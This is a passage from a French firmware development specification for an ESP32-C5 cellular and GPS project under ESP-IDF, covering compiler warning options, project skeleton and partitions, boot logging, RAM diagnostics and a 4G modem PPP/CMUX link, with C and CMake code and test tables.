Points d'attention : le heap poisoning complet et l'optimisation `-Og` ralentissent le firmware et augmentent sa taille ; les durées et les mesures de RAM qui servent aux critères d'acceptation se relèvent en release. Après modification d'un fichier `sdkconfig.*`, supprimer le `sdkconfig` du dossier de build concerné. Pas de commentaire en fin de ligne dans ces fichiers (`CONFIG_X=y  # …`) : le commentaire se met sur sa propre ligne. Noms vérifiés dans ESP-IDF 6.3 : `LOG_MAXIMUM_LEVEL_INFO` n'est pas sélectionnable quand le niveau par défaut est INFO (on prend `LOG_MAXIMUM_EQUALS_DEFAULT`) ; `ESP_COREDUMP_DATA_FORMAT_ELF` est sélectionné automatiquement, on ne le règle pas.

## Options de compilation C

**Principe.** Deux niveaux, à ne pas mélanger. Les options **globales** (optimisation, assertions, protection de pile) passent par `sdkconfig` : elles s'appliquent à tout le build, ESP-IDF compris. Les **avertissements stricts** ne s'appliquent qu'au code du projet (`components/*` et `main`), en `PRIVATE` : ils ne touchent pas le code d'ESP-IDF, qui ne passerait pas `-Werror` avec ces options. Ne pas utiliser `idf_build_set_property(COMPILE_OPTIONS …)` pour les avertissements : cette propriété s'applique à tous les composants.

**Options globales par configuration** (à ajouter aux fichiers `sdkconfig.*`)

| Option | Debug | Release | Effet |
| --- | --- | --- | --- |
| `CONFIG_COMPILER_OPTIMIZATION_*` | `DEBUG` (`-Og`) | `SIZE` (`-Os`) ou `PERF` (`-O2`) | `-Og` garde les variables visibles sous GDB ; `-Os` pour la taille, `-O2` si un scan est trop lent (mesurer) |
| `CONFIG_COMPILER_OPTIMIZATION_ASSERTIONS_ENABLE` | oui | oui | `assert()` actif ; la version `SILENT` ou `DISABLE` masque des bugs en release |
| `CONFIG_COMPILER_STACK_CHECK_MODE_*` | `STRONG` | `NORM` | Protection de pile (`-fstack-protector-*`) : un débordement de tableau local provoque un panic explicite |
| `CONFIG_COMPILER_WARN_WRITE_STRINGS` | oui | oui | Littéraux de chaîne `const` (`-Wwrite-strings`) |
| `CONFIG_COMPILER_HIDE_PATHS_MACROS` | non | oui | Chemins du PC retirés de `__FILE__` dans le binaire |
| `CONFIG_FREERTOS_CHECK_STACKOVERFLOW_CANARY` | oui | oui | Contrôle de la pile à chaque changement de tâche |

Vérifier chaque nom dans `idf.py menuconfig` (menu *Compiler options*) : un nom faux dans `sdkconfig.*` est ignoré sans message.

**Avertissements du projet** — `cmake/warnings.cmake`

```cmake
# Inclus par chaque CMakeLists.txt de composant :
#   include(${CMAKE_CURRENT_LIST_DIR}/../../cmake/warnings.cmake)
#   target_compile_options(${COMPONENT_LIB} PRIVATE ${APP_C_WARNINGS})
set(APP_C_WARNINGS
    -Wall -Wextra -Werror          # base ; tout avertissement bloque le build
    # ESP-IDF ajoute avant nous des -Wno-error=… ciblés, qui l'emportent sur -Werror :
    # on les annule un par un, et on rétablit -Wsign-compare (désactivé par ESP-IDF).
    -Werror=unused-function -Werror=unused-variable -Werror=unused-but-set-variable
    -Werror=deprecated-declarations -Werror=extra
    -Wsign-compare
    -Wshadow                       # variable locale qui en masque une autre
    -Wformat=2                     # formats printf non littéraux, %s sur NULL…
    -Wformat-truncation=2          # snprintf qui peut tronquer (CSV WiGLE, JSON)
    -Wstrict-prototypes            # f() au lieu de f(void)
    -Wmissing-prototypes           # fonction non static sans déclaration dans un .h
    -Wpointer-arith -Wcast-qual
    -Wlogical-op -Wduplicated-cond -Wduplicated-branches
    -Wnull-dereference
    -Wvla                          # pas de tableau de taille variable sur la pile
    -Wdouble-promotion             # float promu en double sans le vouloir
    -Wstack-usage=1536             # fonction dont la trame dépasse 1,5 Ko
    -fstack-usage                  # fichier .su par fichier source (taille de trame)
)
if(APP_ANALYZER)                   # build d'analyse : idf.py -B build-analyse -D APP_ANALYZER=1 build
    list(APPEND APP_C_WARNINGS -fanalyzer)
endif()
```

| Option | Pourquoi ici |
| --- | --- |
| `-Werror=unused-…`, `-Werror=extra`, `-Wsign-compare` | ESP-IDF passe `-Wno-error=unused-variable` (et autres) et `-Wno-sign-compare` avant nos options ; une option ciblée l'emporte sur `-Werror` général, il faut donc les rétablir une par une (constaté en F0-T3) |
| `-Wformat-truncation=2` | Le firmware formate beaucoup avec `snprintf` (CSV, JSON, MAC) : une troncature silencieuse produit une ligne WiGLE invalide |
| `-Wdouble-promotion` | L'ESP32-C5 n'a pas d'unité flottante : `float` et `double` sont émulés en logiciel, `double` coûte encore plus. Garder `double` pour lat / lon, `float` ailleurs, et caster en `(double)` explicitement dans les `printf` |
| `-Wstack-usage`, `-fstack-usage` | Les piles des tâches sont fixes ; une fonction qui pose 2 Ko sur la pile se voit à la compilation, avant le crash |
| `-Wvla` | Un VLA a une taille inconnue à la compilation : interdit dans les tâches à pile fixe |
| `-fanalyzer` | Analyse statique de GCC (fuites, `NULL`, double `free`) ; lente, donc dans un build à part |

**Options écartées** : `-Wconversion`, `-Wsign-conversion` et `-Wundef` se déclenchent dans les en-têtes d'ESP-IDF inclus par ton code (macros `pdMS_TO_TICKS`, `BIT()`, tests `#if CONFIG_…` sur des options non définies) et bloqueraient le build avec `-Werror`. On peut les essayer ponctuellement sans `-Werror`. Ne pas forcer `-std=` : ESP-IDF fixe le standard C pour tous les composants (`idf.py -v build` le montre).

**Outils associés**

```bash
# Les 20 fonctions du projet qui utilisent le plus de pile (fichiers .su)
find build-debug/esp-idf/{core,cellular,gps,scanners,session,cloud,control,main} -name '*.su' \
     -exec cat {} + | sort -t$'\t' -k2 -n -r | head -20
# Analyse clang-tidy du projet (outil esp-clang installé par idf_tools)
idf.py clang-check
```

**Points d'attention.** Si l'une des options retenues se déclenche dans un en-tête d'ESP-IDF de ta version (et non dans ton code), la retirer de la liste plutôt que modifier ESP-IDF. Les options d'avertissement ne changent pas le binaire, seulement ce que le build accepte : elles sont identiques en debug et en release. `-Wstack-usage` ne voit pas les appels indirects ni les `printf` internes : il complète `diag_print_stack()` (F2), ne le remplace pas. Une bibliothèque tierce ajoutée au projet ne reçoit pas `APP_C_WARNINGS` : la placer dans `managed_components/` ou dans un composant sans cette ligne.

**Vérification**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| C-T1 | Inspection | Build debug et release depuis un dépôt propre. | Zéro avertissement ; options visibles dans `idf.py -v build`. |
| C-T2 | Inspection | Variable locale volontairement masquée dans `session.c`. | Le build échoue sur `-Wshadow`. |
| C-T3 | Analyse | Commande `.su` ci-dessus. | Aucune fonction du projet > 1,5 Ko ; les 5 plus grosses notées. |
| C-T4 | Analyse | Build `APP_ANALYZER=1`. | Chaque avertissement corrigé ou justifié dans le journal de bord. |

## F0 — Squelette du projet et build

**Objectif.** Un projet qui compile en debug et en release, démarre, et dont les dépendances entre composants sont vérifiées par le build.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F0-01 | Le projet compile sans avertissement dans les deux configurations. | DOIT | T |
| F0-02 | Sept composants (`core`, `cellular`, `gps`, `scanners`, `session`, `cloud`, `control`) et `main`, chacun avec ses dépendances déclarées. `control` reste vide jusqu'à F15. | DOIT | I |
| F0-03 | Les versions des composants gérés sont figées (`dependencies.lock` versionné). | DOIT | I |
| F0-04 | Les limites et l'option `APP_SELFTEST` sont dans Kconfig ou `app_config.h`. | DEVRAIT | I |

**Possible / pas possible.** La table de partitions et la taille Flash se choisissent ici : les modifier plus tard impose un reflashage complet par câble (NVS effacée). Les avertissements des composants d'ESP-IDF ne sont pas sous ton contrôle : `-Werror` s'applique à tes composants seulement.

**Fonctionnement.** CMake parcourt `components/` et `managed_components/`, résout les `REQUIRES`, génère `sdkconfig.h`, puis compile chaque composant en bibliothèque statique liée dans l'ELF. `main` dépend implicitement de tous les composants.

**Implémentation**

```cmake
# CMakeLists.txt (racine)
cmake_minimum_required(VERSION 3.22)
include($ENV{IDF_PATH}/tools/cmake/project.cmake)
project(projet_esp32c5)
```

```cmake
# components/gps/CMakeLists.txt (même modèle pour chaque composant)
idf_component_register(SRCS "gps.c" "gps_parse.c"
                       INCLUDE_DIRS "include"
                       REQUIRES core cellular)
include(${CMAKE_CURRENT_LIST_DIR}/../../cmake/warnings.cmake)   # voir « Options de compilation C »
target_compile_options(${COMPONENT_LIB} PRIVATE ${APP_C_WARNINGS})
```

```yaml
# main/idf_component.yml
dependencies:
  idf: ">=6.3"
  espressif/esp_modem: "*"
  espressif/mqtt: "*"      # retiré d'ESP-IDF en v6.0
  espressif/cjson: "*"     # idem
```

```
# partitions.csv (Flash 16 Mo ; l'espace libre restant permettra d'ajouter des partitions OTA)
# Name,   Type, SubType,  Offset, Size
nvs,      data, nvs,      ,       0x6000
phy_init, data, phy,      ,       0x1000
factory,  app,  factory,  ,       3M
coredump, data, coredump, ,       64K
```

```
# main/Kconfig.projbuild
menu "Application"
    config APP_SELFTEST
        bool "Tests unitaires au démarrage"
        default n
endmenu
```

**Étapes de dev**

1. `idf.py create-project projet_esp32c5`, `idf.py set-target esp32c5`.
2. `idf.py create-component -C components <nom>` pour les sept composants ; un `.h` public par composant avec des fonctions qui renvoient `ESP_OK`.
3. `REQUIRES` de chaque composant selon la structure du projet.
4. `idf_component.yml`, `partitions.csv`, les trois fichiers `sdkconfig.*`, `Kconfig.projbuild`, `.gitignore`, `secrets.h.example` (copié en `secrets.h`).
5. Premier build debug et release ; commit avec `dependencies.lock`.

**Points d'attention.** Le nom du dossier est le nom du composant. Un `#include` introuvable signale un `REQUIRES` manquant, pas un chemin à ajouter à la main. `idf.py set-target` régénère `sdkconfig`. Ne jamais versionner `build*/`, `managed_components/`, `sdkconfig` ni `secrets.h` (tous dans `.gitignore`).

**Logs.** Une seule ligne à ce stade : `I main: démarrage`.

**Debug.** `idf.py -v build` (commandes complètes), `idf.py reconfigure` (relance CMake), `idf.py partition-table` (offsets réels), `idf.py show-efuse-table`.

**RAM.** `idf.py size` donne l'occupation statique (DRAM, IRAM, Flash) ; `idf.py size-components` la détaille par composant. Noter ces valeurs comme référence : chaque fonctionnalité suivante les fait croître.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F0-T1 | Intégration | Build debug puis release depuis un dépôt fraîchement cloné. | Les deux builds réussissent, zéro avertissement dans tes composants. |
| F0-T2 | Système | Flash + moniteur. | Logs `ESP-ROM`, `boot`, puis `I main: démarrage` ; pas de redémarrage en boucle. |
| F0-T3 | Inspection | Ajouter `#include "gps.h"` dans `scanners`. | Le build échoue (dépendance non déclarée). |
| F0-T4 | Analyse | `idf.py size` en&#32; release. | Valeurs consignées (référence mémoire). |

## F1 — Journalisation et identification du firmware

**Objectif.** Savoir, à chaque démarrage, quel firmware tourne et pourquoi la carte a redémarré, puis suivre chaque composant dans les logs avec un niveau de détail réglable.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F1-01 | Au démarrage : nom et version du firmware, date de build, version d'ESP-IDF, révision de puce, raison du reset, numéro de démarrage. | DOIT | D |
| F1-02 | Un TAG par fichier source ; aucun `printf` dans le code applicatif. | DOIT | I |
| F1-03 | Niveaux respectés : E erreur non récupérée, W anomalie récupérée, I changement d'état, D détail de débogage. | DOIT | I |
| F1-04 | Niveau réglable par TAG à l'exécution (debug). | DEVRAIT | T |
| F1-05 | Les erreurs récentes (E, W) sont gardées en RAM pour être renvoyées dans le message d'état (F14). | PEUT | D |

**Possible / pas possible.** Les logs sortent uniquement sur la console série (USB) : sans câble, ils sont perdus, sauf ceux recopiés en RAM (F1-05) puis envoyés par MQTT. L'écriture est synchrone : à 115 200 bauds, une ligne de 100 caractères bloque la tâche environ 9 ms. `ESP_LOGx` est interdit dans une ISR ou une section critique.

**Fonctionnement.** `ESP_LOGx` filtre selon le niveau du TAG, formate la ligne (niveau, temps, TAG, message) et l'écrit via `vprintf` sur la console. Les niveaux au-delà de `CONFIG_LOG_MAXIMUM_LEVEL` sont retirés à la compilation.

**Implémentation** — `components/core/diag.c` (`PRIV_REQUIRES esp_app_format nvs_flash`)

```c
#include <inttypes.h>
#include "esp_app_desc.h"
#include "esp_chip_info.h"
#include "esp_system.h"
#include "esp_log.h"
#include "nvs.h"

static const char *TAG = "diag";

static const char *reset_str(esp_reset_reason_t r)
{
    switch (r) {
    case ESP_RST_POWERON:  return "POWERON";
    case ESP_RST_EXT:      return "EXT";
    case ESP_RST_SW:       return "SW";
    case ESP_RST_PANIC:    return "PANIC";
    case ESP_RST_INT_WDT:  return "INT_WDT";
    case ESP_RST_TASK_WDT: return "TASK_WDT";
    case ESP_RST_WDT:      return "WDT";
    case ESP_RST_BROWNOUT: return "BROWNOUT";
    default:               return "AUTRE";
    }
}

uint32_t diag_boot_count_increment(void)       // nécessite nvs_flash_init() avant
{
    nvs_handle_t h; uint32_t n = 0;
    if (nvs_open("diag", NVS_READWRITE, &h) != ESP_OK) return 0;
    nvs_get_u32(h, "boots", &n);                // NOT_FOUND au 1er démarrage : n reste 0
    nvs_set_u32(h, "boots", ++n);
    nvs_commit(h);
    nvs_close(h);
    return n;
}

void diag_print_boot_info(uint32_t boot)
{
    const esp_app_desc_t *a = esp_app_get_description();
    esp_chip_info_t c; esp_chip_info(&c);
    ESP_LOGI(TAG, "%s %s (%s %s), IDF %s", a->project_name, a->version, a->date, a->time, a->idf_ver);
    ESP_LOGI(TAG, "puce rév. v%d.%d, reset %s, démarrage n°%" PRIu32,
             c.revision / 100, c.revision % 100, reset_str(esp_reset_reason()), boot);
}
```

**Conventions de log**

| Niveau | Quand | Exemple |
| --- | --- | --- |
| E | Erreur non récupérée ou action abandonnée | `E cloud: publication refusée (-2, outbox pleine)` |
| W | Anomalie récupérée, nouvel essai | `W cellular: IP perdue, essai 2/5 dans 10 s` |
| I | Changement d'état, résumé | \`I session: #17 48.85660,2.35220 |
| D | Détail utile au débogage | `D gps: réponse brute "+CGNSINF: 1,1,..."` |
| V | Trace très verbeuse | trames, octets |

**Étapes de dev**

1. `diag.c` et son en-tête dans `core`.
2. Dans `app_main` : `nvs_flash_init()` (avec effacement si `ESP_ERR_NVS_NO_FREE_PAGES` ou `ESP_ERR_NVS_NEW_VERSION_FOUND`), puis `diag_print_boot_info(diag_boot_count_increment())`.
3. En debug, régler les niveaux par composant au démarrage : `esp_log_level_set("cellular", ESP_LOG_DEBUG)`.
4. Option F1-05 : `esp_log_set_vprintf(hook)` ; le hook appelle la fonction d'origine puis recopie les lignes commençant par `E` ou `W` dans un tampon circulaire statique.

**Points d'attention.** Sur RISC-V, `uint32_t` est un `unsigned long` : utiliser `PRIu32` / `PRIx32` (sinon `-Wformat` échoue avec `-Werror`). Un format flottant (`%f`) consomme plusieurs centaines d'octets de pile : prévoir au moins 3 Ko de pile dans toute tâche qui logue. Ne pas loguer dans une boucle rapide (scan, réception UART) : résumer une fois par itération. Le hook F1-05 ne doit ni bloquer ni loguer lui-même (récursion).

**Debug**

- Filtrage dans le moniteur : `idf.py monitor --print-filter "cellular:D gps:I *:W"`.
- Horodatage PC : `idf.py monitor --timestamps`.
- Enregistrement dans un fichier : `Ctrl+T` puis `Ctrl+L` dans le moniteur.
- Heure réelle dans les logs, une fois l'heure réglée (F6) : `CONFIG_LOG_TIMESTAMP_SOURCE_SYSTEM`.

**RAM.** Négligeable en statique. Tampon F1-05 : taille fixe (par exemple 20 lignes × 96 octets ≈ 2 Ko).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F1-T1 | Système | Démarrage à froid. | Les deux lignes `diag` apparaissent avec version, IDF, révision, reset `POWERON`. |
| F1-T2 | Robustesse | Appeler `esp_restart()`, puis `abort()` (build debug). | Reset affiché `SW`, puis `PANIC` ; le numéro de démarrage augmente de 1 à chaque fois. |
| F1-T3 | Intégration | `esp_log_level_set("gps", ESP_LOG_DEBUG)`. | Lignes D visibles pour `gps` seulement. |
| F1-T4 | Inspection | `grep -rn "printf(" components/`. | Aucun résultat hors code de test. |

## F2 — Mesure et affichage de la RAM

**Objectif.** Afficher à la demande et périodiquement la mémoire libre, le minimum atteint, la fragmentation et la pile restante de chaque tâche, pour détecter fuites et débordements avant qu'ils ne fassent planter la carte.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F2-01 | `diag_print_mem()` affiche, pour la RAM interne : libre, minimum depuis le démarrage, plus gros bloc allouable ; et la PSRAM libre si présente. | DOIT | D |
| F2-02 | La pile minimale restante de `scan_task` et `cloud_task` est affichée. | DOIT | D |
| F2-03 | Un avertissement W est émis si la RAM interne libre passe sous `HEAP_ALERT_BYTES`. | DOIT | T |
| F2-04 | En debug : tableau des tâches (état, priorité, pile, part de CPU). | DEVRAIT | D |
| F2-05 | Toute allocation échouée est journalisée avec sa taille et ses capacités. | DEVRAIT | T |
| F2-06 | Recherche de fuite par heap tracing sur une session. | PEUT | T |

**Possible / pas possible.** Les valeurs sont des instantanés : seul le minimum garde la trace des pics. On ne mesure pas directement la RAM consommée par un composant à l'exécution (seul le heap tracing attribue des allocations à leur appelant). La mémoire libre n'est pas forcément allouable d'un bloc : c'est le plus gros bloc qui compte pour une grosse allocation. Le tableau des tâches et les statistiques CPU n'existent qu'avec les options de trace (build debug).

**Fonctionnement.** L'allocateur tient à jour, par région, l'espace libre et le plus bas niveau atteint. FreeRTOS remplit chaque pile d'un motif connu à la création : `uxTaskGetStackHighWaterMark()` compte les octets jamais écrits depuis.

**Implémentation** — `components/core/diag.c` (suite)

```c
#include "esp_heap_caps.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

void diag_print_mem(const char *where)
{
    size_t f  = heap_caps_get_free_size(MALLOC_CAP_INTERNAL);
    size_t mn = heap_caps_get_minimum_free_size(MALLOC_CAP_INTERNAL);
    size_t lb = heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL);
    ESP_LOGI(TAG, "[%s] RAM interne : libre %u o, min %u o, plus gros bloc %u o, frag %u %%",
             where, (unsigned)f, (unsigned)mn, (unsigned)lb,
             f ? (unsigned)(100 - lb * 100 / f) : 0);
#if CONFIG_SPIRAM
    ESP_LOGI(TAG, "[%s] PSRAM : libre %u o, min %u o", where,
             (unsigned)heap_caps_get_free_size(MALLOC_CAP_SPIRAM),
             (unsigned)heap_caps_get_minimum_free_size(MALLOC_CAP_SPIRAM));
#endif
    if (f < HEAP_ALERT_BYTES) ESP_LOGW(TAG, "RAM interne basse : %u o", (unsigned)f);
}

void diag_print_stack(const char *name, TaskHandle_t t)   // t = NULL : tâche courante
{
    ESP_LOGI(TAG, "pile %s : %u o jamais utilisés", name, (unsigned)uxTaskGetStackHighWaterMark(t));
}

#if CONFIG_FREERTOS_USE_STATS_FORMATTING_FUNCTIONS
void diag_print_tasks(void)
{
    static char buf[1536];                      // statique : pas sur la pile appelante
    // IDF 6.3 embarque FreeRTOS V10.5.1 : vTaskList() / vTaskGetRunTimeStats(), sans taille de tampon ;
    // vérifier uxTaskGetNumberOfTasks() × ~40 o < sizeof buf avant l'appel.
    vTaskList(buf);
    ESP_LOGI(TAG, "tâche / état / prio / pile min / n°\n%s", buf);
    vTaskGetRunTimeStats(buf);
    ESP_LOGI(TAG, "tâche / temps / %% CPU\n%s", buf);
}
#endif

static void on_alloc_failed(size_t size, uint32_t caps, const char *fn)
{
    ESP_DRAM_LOGE("diag", "%s : allocation de %u o impossible (caps 0x%" PRIx32 ")",
                  fn, (unsigned)size, caps);
}

void diag_init(void)
{
    heap_caps_register_failed_alloc_callback(on_alloc_failed);
}
```

Recherche de fuite (F2-06, build debug avec `CONFIG_HEAP_TRACING_STANDALONE`) :

```c
#include "esp_heap_trace.h"
static heap_trace_record_t s_rec[100];          // en RAM interne

heap_trace_init_standalone(s_rec, 100);          // une fois
heap_trace_start(HEAP_TRACE_LEAKS);
run_one_session();                               // code suspect
heap_trace_stop();
heap_trace_dump();                               // allocations non libérées + appelants
```

**Lecture des indicateurs**

| Indicateur | Normal | Problème |
| --- | --- | --- |
| RAM libre | Oscille d'une session à l'autre | Baisse à chaque session : fuite |
| Minimum | Se stabilise après quelques sessions et reconnexions | Continue de baisser après 1 h : fuite ou pic croissant |
| Fragmentation | Stable | Monte régulièrement : allocations de tailles variables entrelacées |
| Pile minimale | Plus de 512 o restants | Moins de 256 o : débordement imminent |

**Étapes de dev**

1. `diag_print_mem()`, `diag_print_stack()`, `diag_init()` ; appel de `diag_init()` en tête d'`app_main`.
2. Appel de `diag_print_mem("boot")` à la fin d'`app_main`, puis à la fin de chaque session (F10) et après chaque connexion MQTT (F11).
3. `diag_print_stack()` dans `scan_task` et `cloud_task`, une fois par boucle.
4. `diag_print_tasks()` en debug uniquement, toutes les 5 minutes depuis `cloud_task`.
5. Faire un essai de fuite volontaire (F2-T2) pour valider la méthode.

**Points d'attention.** Le callback d'allocation échouée peut être appelé depuis n'importe quel contexte : n'utiliser que `ESP_DRAM_LOGE`, jamais de logique lourde. Les tampons de `diag_print_tasks()` sont statiques : ne pas l'appeler depuis deux tâches. Les premières minutes ne sont pas représentatives (TLS, PPP et BLE allouent au premier usage) : comparer le minimum après 30 min et après 2 h. Le heap tracing ralentit et alloue lui-même : ne jamais le laisser en release.

**Logs.** `I diag: [session] RAM interne : libre …, min …, plus gros bloc …, frag … %`, `I diag: pile scan : … o jamais utilisés`, `W diag: RAM interne basse`, `E diag: allocation impossible`.

**Debug.** `heap_caps_print_heap_info(MALLOC_CAP_INTERNAL)` (détail par région) ; `heap_caps_check_integrity_all(true)` (vérifie la cohérence du tas, avec heap poisoning) ; `idf.py size-components` pour la part statique de chaque composant.

**RAM.** Tampon de `diag_print_tasks()` : 1,5 Ko statique (debug). Tableau de heap tracing : 100 enregistrements, quelques Ko (debug).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F2-T1 | Système | Démarrage, puis 10 sessions. | Une ligne RAM au boot et après chaque session ; valeurs cohérentes (plus gros bloc ≤ libre ≤ total). |
| F2-T2 | Robustesse | Fuite volontaire : `malloc(1024)` sans `free` à chaque session, avec heap tracing. | Le minimum baisse d'environ 1 Ko par session ; `heap_trace_dump()` désigne la ligne fautive. |
| F2-T3 | Analyse | Après 2 h, relever la pile minimale de chaque tâche applicative. | Marge ≥ 512 o ; sinon, augmenter la pile et consigner la nouvelle taille. |
| F2-T4 | Robustesse | `heap_caps_malloc(2 * 1024 * 1024, MALLOC_CAP_INTERNAL)` en debug (avec PSRAM, un `malloc()` de 2 Mo réussit en PSRAM). | Ligne `E diag: … allocation de 2097152 o impossible` ; pas de plantage si le retour NULL est traité. |
| F2-T5 | Endurance | 2 h, intervalle 60 s. | Minimum de RAM interne stable (variation < 2 Ko sur la dernière heure). |

## F3 — Liaison modem : UART, esp\_modem, CMUX, PPP

**Objectif.** Obtenir une adresse IP par la 4G tout en gardant un canal de commandes AT disponible, et exposer l'état de la connexion au reste du firmware.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F3-01 | Après démarrage, une adresse IP est obtenue par PPP en mode CMUX en moins de 90 s (antenne, SIM et couverture correctes). | DOIT | T |
| F3-02 | `cellular_is_connected()` et `cellular_wait_ip(ms)` reflètent l'état réel (événements IP). | DOIT | T |
| F3-03 | SIM absente ou verrouillée, modem muet, réseau absent : erreur explicite renvoyée et journalisée, sans plantage. | DOIT | T |
| F3-04 | Contrôle de flux matériel RTS/CTS activé des deux côtés si les broches sont câblées. | DEVRAIT | I |
| F3-05 | Au démarrage, journalisation de l'IP, du niveau de signal et de l'état d'enregistrement. | DOIT | D |

**Possible / pas possible.** Avec CMUX, PPP et commandes AT fonctionnent en même temps sur une seule UART ; sans CMUX, aucune commande AT n'est possible une fois PPP lancé. Le débit est plafonné par l'UART (≈ 11 Ko/s à 115 200 bauds), suffisant pour des messages JSON de quelques Ko. Le port UART du modem est exclusif à esp\_modem. L'adresse obtenue est privée : la carte n'est pas joignable depuis Internet. Certains modems exigent des commandes d'initialisation propres non couvertes par le DCE générique.

**Fonctionnement**

1. Création de l'interface `esp_netif` PPP.
2. Création du DTE (UART + tâche de réception) et du DCE (bibliothèque de commandes).
3. `AT` jusqu'à réponse (le modem met plusieurs secondes à démarrer), vérification de la SIM et de l'enregistrement réseau.
4. `esp_modem_set_mode(CMUX)` : `AT+CMUX`, ouverture des canaux, numérotation, négociation PPP (LCP, IPCP).
5. `IP_EVENT_PPP_GOT_IP` : l'IP et les DNS sont connus ; le reste du firmware peut utiliser le réseau.

**Implémentation** — `components/cellular/modem.c` (`PRIV_REQUIRES esp_modem esp_netif esp_event`)

```c
#include <string.h>
#include "esp_modem_api.h"
#include "esp_netif.h"
#include "esp_event.h"
#include "esp_check.h"
#include "freertos/event_groups.h"
#include "app_config.h"

static const char *TAG = "cellular";
static esp_modem_dce_t *s_dce;
static esp_netif_t *s_ppp;
static EventGroupHandle_t s_eg;
#define BIT_IP BIT0

static void on_ip(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    if (id == IP_EVENT_PPP_GOT_IP) {
        const ip_event_got_ip_t *e = data;
        ESP_LOGI(TAG, "PPP connecté, IP " IPSTR, IP2STR(&e->ip_info.ip));
        xEventGroupSetBits(s_eg, BIT_IP);
    } else if (id == IP_EVENT_PPP_LOST_IP) {
        ESP_LOGW(TAG, "PPP : IP perdue");
        xEventGroupClearBits(s_eg, BIT_IP);
    }
}

static bool wait_registered(int timeout_s)
{
    char r[64];
    for (int i = 0; i < timeout_s / 2; i++) {
        if (esp_modem_at(s_dce, "AT+CEREG?", r, 1000) == ESP_OK &&
            (strstr(r, ",1") || strstr(r, ",5"))) return true;   // 1 domicile, 5 itinérance
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
    return false;
}

esp_err_t cellular_start(void)                      // esp_netif_init() fait dans app_main
{
    s_eg = xEventGroupCreate();
    ESP_RETURN_ON_FALSE(s_eg, ESP_ERR_NO_MEM, TAG, "event group");
    esp_event_handler_instance_register(IP_EVENT, ESP_EVENT_ANY_ID, on_ip, NULL, NULL);

    esp_netif_config_t ncfg = ESP_NETIF_DEFAULT_PPP();
    s_ppp = esp_netif_new(&ncfg);

    esp_modem_dte_config_t dte = ESP_MODEM_DTE_DEFAULT_CONFIG();
    dte.uart_config.port_num       = MODEM_UART;           // UART_NUM_1
    dte.uart_config.tx_io_num      = MODEM_TX;
    dte.uart_config.rx_io_num      = MODEM_RX;
    dte.uart_config.rts_io_num     = MODEM_RTS;
    dte.uart_config.cts_io_num     = MODEM_CTS;
    dte.uart_config.flow_control   = ESP_MODEM_FLOW_CONTROL_HW;
    dte.uart_config.baud_rate      = 115200;
    dte.uart_config.rx_buffer_size = 4096;
    dte.uart_config.tx_buffer_size = 1024;
    dte.dte_buffer_size            = 2048;
    dte.task_stack_size            = 4096;
    dte.task_priority              = 5;

    esp_modem_dce_config_t dce = ESP_MODEM_DCE_DEFAULT_CONFIG(MODEM_APN);
    s_dce = esp_modem_new_dev(MODEM_DEVICE, &dte, &dce, s_ppp);   // ex. ESP_MODEM_DCE_SIM7600
    ESP_RETURN_ON_FALSE(s_dce, ESP_FAIL, TAG, "esp_modem_new_dev");

    esp_err_t err = ESP_FAIL;
    for (int i = 0; i < 15 && err != ESP_OK; i++) {
        err = esp_modem_sync(s_dce);
        if (err != ESP_OK) vTaskDelay(pdMS_TO_TICKS(1000));
    }
    ESP_RETURN_ON_ERROR(err, TAG, "le modem ne répond pas à AT");

    bool sim_ready = false;
    ESP_RETURN_ON_ERROR(esp_modem_read_pin(s_dce, &sim_ready), TAG, "lecture SIM");
    ESP_RETURN_ON_FALSE(sim_ready, ESP_ERR_INVALID_STATE, TAG, "SIM absente ou PIN requis");

    int rssi = 99, ber = 99;
    esp_modem_get_signal_quality(s_dce, &rssi, &ber);
    ESP_LOGI(TAG, "signal CSQ %d (%d dBm)", rssi, rssi == 99 ? 0 : -113 + 2 * rssi);
    ESP_RETURN_ON_FALSE(wait_registered(60), ESP_ERR_TIMEOUT, TAG, "pas d'enregistrement réseau");

    if (MODEM_HW_FLOW) esp_modem_set_flow_control(s_dce, 2, 2);   // AT+IFC=2,2
    ESP_RETURN_ON_ERROR(esp_modem_set_mode(s_dce, ESP_MODEM_MODE_CMUX), TAG, "passage en CMUX");
    return ESP_OK;
}

bool cellular_is_connected(void) { return xEventGroupGetBits(s_eg) & BIT_IP; }

bool cellular_wait_ip(uint32_t ms)
{
    return xEventGroupWaitBits(s_eg, BIT_IP, pdFALSE, pdTRUE, pdMS_TO_TICKS(ms)) & BIT_IP;
}

esp_modem_dce_t *cellular_dce(void) { return s_dce; }   // réservé à at.c (F5)
```

**Étapes de dev**

1. Valider le modem seul, sans firmware : adaptateur USB-série 3,3 V sur ses broches, terminal à 115 200 bauds (`picocom`, `minicom`), puis `AT`, `AT+CPIN?`, `AT+CSQ`, `AT+CEREG?`, `AT+CGDCONT?`.
2. Reprendre ton code de test existant dans `modem.c`, derrière `cellular_start()`.
3. Ajouter le groupe d'événements et les deux fonctions d'état.
4. Ajouter les vérifications SIM et enregistrement, avec leurs erreurs.
5. Dans `app_main` : `cellular_start()` sans `ESP_ERROR_CHECK`, puis `cellular_wait_ip(90000)` et log du résultat.

**Points d'attention.** TX de l'ESP32 vers RX du modem et inversement, idem RTS vers CTS. Niveaux logiques : 3,3 V côté ESP32, vérifier ceux du modem (souvent 1,8 V : adaptateur obligatoire). Le modem doit avoir sa propre alimentation, capable des pics d'émission. Le contrôle de flux doit être activé des deux côtés ou désactivé des deux côtés. Ne jamais appeler une fonction esp\_modem depuis un handler d'événement. Après un reset de l'ESP32 seul, le modem peut rester en CMUX : traiter ce cas en F4.

